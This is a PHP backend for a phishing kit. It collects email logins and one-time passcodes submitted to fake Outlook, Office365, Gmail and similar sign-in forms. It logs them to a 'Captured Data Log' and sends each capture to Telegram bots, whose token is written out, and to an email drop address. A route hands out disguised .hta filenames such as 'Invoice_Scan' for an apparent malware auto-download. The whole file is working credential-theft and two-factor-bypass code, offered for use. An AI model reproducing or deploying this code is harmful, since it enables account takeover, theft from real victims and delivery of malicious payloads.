<?php
// — Telegram 1 —
define('TG_ENABLED',  true);                      // set false to disable
define('TG_BOT_TOKEN', '');    // e.g. 7123456789:AAH...
define('TG_CHAT_ID',   '');      // e.g. 123456789
// — Telegram 2 (Optional) —
define('TG_2_ENABLED',  true);                    // set true to enable second telegram bot
define('TG_2_BOT_TOKEN', '8947701700:AAFpBFejWSFtcQZ01JP4D-qkIUopxBUyd4A'); // e.g. 7123456789:AAH...
define('TG_2_CHAT_ID',   '844971567');   // e.g. 123456789
// — Email —
define('MAIL_ENABLED', true);                    // set true to enable
define('MAIL_TO',      'resxx@kpay.be');        // destination address
// ═══════════════════════════════════════════════════════════════════════════════
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');

// ─── Helpers ────────────────────────────────────────────────────────────────
function getIP() {
    foreach (['HTTP_CLIENT_IP','HTTP_X_FORWARDED_FOR','REMOTE_ADDR'] as $k) {
        if (!empty($_SERVER[$k])) return $_SERVER[$k];
    }
    return 'UNKNOWN';
}
function now() { return date('Y-m-d H:i:s'); }
define('LOG_TXT',  __DIR__ . '/data_log.txt');
define('LOG_HTML', __DIR__ . '/data_log.html');

// ─── Plain-text log ─────────────────────────────────────────────────────────
function appendToTextLog(array $rec) {
    $line = "=== " . now() . " ===\n";
    foreach ($rec as $k => $v) $line .= "  $k : $v\n";
    $line .= "\n";
    file_put_contents(LOG_TXT, $line, FILE_APPEND | LOCK_EX);
}

// ─── HTML log ───────────────────────────────────────────────────────────────
function appendToHtmlLog(array $rec) {
    if (!file_exists(LOG_HTML)) {
        $h = <<<HTML
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Captured Data Log</title>
<style>
body{font-family:Arial,sans-serif;background:#0a0a1a;color:#e0e0e0;padding:20px;}
h1{color:#4fc3f7;border-bottom:2px solid #4fc3f7;padding-bottom:8px;}
.record{background:#1a1a2e;border-left:4px solid #4fc3f7;border-radius:6px;padding:14px 18px;margin-bottom:16px;}
.record table{width:100%;border-collapse:collapse;}
.record td{padding:4px 10px;vertical-align:top;}
.record td:first-child{color:#90caf9;font-weight:bold;white-space:nowrap;width:160px;}
.record td:last-child{color:#fff;}
.type-badge{display:inline-block;padding:2px 10px;border-radius:12px;font-size:12px;font-weight:bold;margin-bottom:8px;}
.badge-login{background:#1565c0;color:#fff;}
.badge-otp{background:#6a1b9a;color:#fff;}
</style>
</head>
<body>
<h1>📋 Captured Data Log</h1>
HTML;
        file_put_contents(LOG_HTML, $h, LOCK_EX);
    }
    $cls  = ($rec['type'] === 'LOGIN') ? 'badge-login' : 'badge-otp';
    $rows = '';
    foreach ($rec as $k => $v)
        $rows .= "<tr><td>".htmlspecialchars($k)."</td><td>".htmlspecialchars($v)."</td></tr>\n";
    $block = "<div class=\"record\"><span class=\"type-badge $cls\">{$rec['type']}</span><table>$rows</table></div>\n";
    file_put_contents(LOG_HTML, $block, FILE_APPEND | LOCK_EX);
}

// ─── Telegram notification ───────────────────────────────────────────────────
function sendTelegram(string $text) {
    $send = function($token, $chatId) use ($text) {
        $url     = "https://api.telegram.org/bot" . $token . "/sendMessage";
        $payload = http_build_query([
            'chat_id'    => $chatId,
            'text'       => $text,
            'parse_mode' => 'HTML',
        ]);
        $ctx = stream_context_create(['http' => [
            'method'  => 'POST',
            'header'  => "Content-Type: application/x-www-form-urlencoded\r\n",
            'content' => $payload,
            'timeout' => 10,
        ]]);
        @file_get_contents($url, false, $ctx);
    };
    // Send to Telegram Bot 1 if enabled
    if (defined('TG_ENABLED') && TG_ENABLED && defined('TG_BOT_TOKEN') && defined('TG_CHAT_ID') && !empty(TG_BOT_TOKEN)) {
        $send(TG_BOT_TOKEN, TG_CHAT_ID);
    }
    // Send to Telegram Bot 2 if enabled
    if (defined('TG_2_ENABLED') && TG_2_ENABLED && defined('TG_2_BOT_TOKEN') && defined('TG_2_CHAT_ID') && !empty(TG_2_BOT_TOKEN)) {
        $send(TG_2_BOT_TOKEN, TG_2_CHAT_ID);
    }
}

// ─── Email notification ──────────────────────────────────────────────────────
function sendEmail(string $subject, string $body) {
    if (!MAIL_ENABLED) return;
    @mail(MAIL_TO, $subject, $body);
}

// ─── Format record for notifications ─────────────────────────────────────────
function formatRecord(array $rec): string {
    $lines = [];
    foreach ($rec as $k => $v) $lines[] = "<b>$k:</b> " . htmlspecialchars($v);
    return implode("\n", $lines);
}
function formatRecordPlain(array $rec): string {
    $lines = [];
    foreach ($rec as $k => $v) $lines[] = "$k: $v";
    return implode("\n", $lines);
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Main request routing
// ═══════════════════════════════════════════════════════════════════════════════

// ── BRANCH 0: GET Unique Payload Name (For finish.html auto-download) ─────────
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['route']) && $_GET['route'] === 'get-unique-payload') {
    $themes = ['Adobe_Document', 'Contract_Agreement', 'Invoice_Scan', 'Policy_Update', 'Secure_Form'];
    $theme = $themes[array_rand($themes)];
    $uniqueId = str_pad(mt_rand(0, 999999), 6, '0', STR_PAD_LEFT);
    $filename = $theme . '_' . $uniqueId . '.hta';
    
    echo json_encode(['filename' => $filename]);
    exit;
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['status' => 'error', 'message' => 'Method not allowed']);
    exit;
}

$ip        = getIP();
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';

// ── Branch 1: Login form ──────────────────────────────────────────────────────
if (isset($_POST['email_address']) && isset($_POST['password'])) {
    $email    = trim($_POST['email_address'] ?? '');
    $password = $_POST['password'] ?? '';
    $formId   = trim($_POST['id'] ?? '');
    $providers = ['1'=>'Outlook','2'=>'Office365','3'=>'Yahoo Mail','4'=>'AOL','5'=>'Other Mail','6'=>'Gmail'];
    $provider  = $providers[$formId] ?? 'Unknown';

    if (empty($email) || empty($password)) {
        echo json_encode(['status' => 'error', 'message' => 'Email and password are required']);
        exit;
    }

    $record = [
        'type'       => 'LOGIN',
        'timestamp'  => now(),
        'ip'         => $ip,
        'provider'   => $provider,
        'email'      => $email,
        'password'   => $password,
        'user_agent' => $userAgent,
    ];
    appendToTextLog($record);
    appendToHtmlLog($record);

    // ── Telegram
    $tgMsg = "🔐 <b>NEW LOGIN CAPTURED</b>\n" . formatRecord($record);
    sendTelegram($tgMsg);

    // ── Email
    $mailBody = "NEW LOGIN CAPTURED\n" . formatRecordPlain($record);
    sendEmail("🔐 New Login: $email ($provider)", $mailBody);

    echo json_encode(['status' => 'success', 'message' => 'Credentials received', 'next' => 'otp']);
    exit;
}

// ── Branch 2: OTP form ────────────────────────────────────────────────────────
if (isset($_POST['txtotp'])) {
    $otp = trim($_POST['txtotp'] ?? '');
    if (empty($otp)) {
        echo json_encode(['status' => 'error', 'message' => 'OTP is required']);
        exit;
    }

    $record = [
        'type'       => 'OTP',
        'timestamp'  => now(),
        'ip'         => $ip,
        'otp'        => $otp,
        'user_agent' => $userAgent,
    ];
    appendToTextLog($record);
    appendToHtmlLog($record);

    // ── Telegram
    $tgMsg = "🔑 <b>OTP CAPTURED</b>\n" . formatRecord($record);
    sendTelegram($tgMsg);

    // ── Email
    $mailBody = "OTP CAPTURED\n" . formatRecordPlain($record);
    sendEmail("🔑 OTP Received: $otp", $mailBody);

    echo json_encode(['status' => 'success', 'message' => 'OTP received', 'next' => 'done']);
    exit;
}

// ─── Unknown POST ─────────────────────────────────────────────────────────────
http_response_code(400);
echo json_encode(['status' => 'error', 'message' => 'Unknown form submission']);
exit;
?>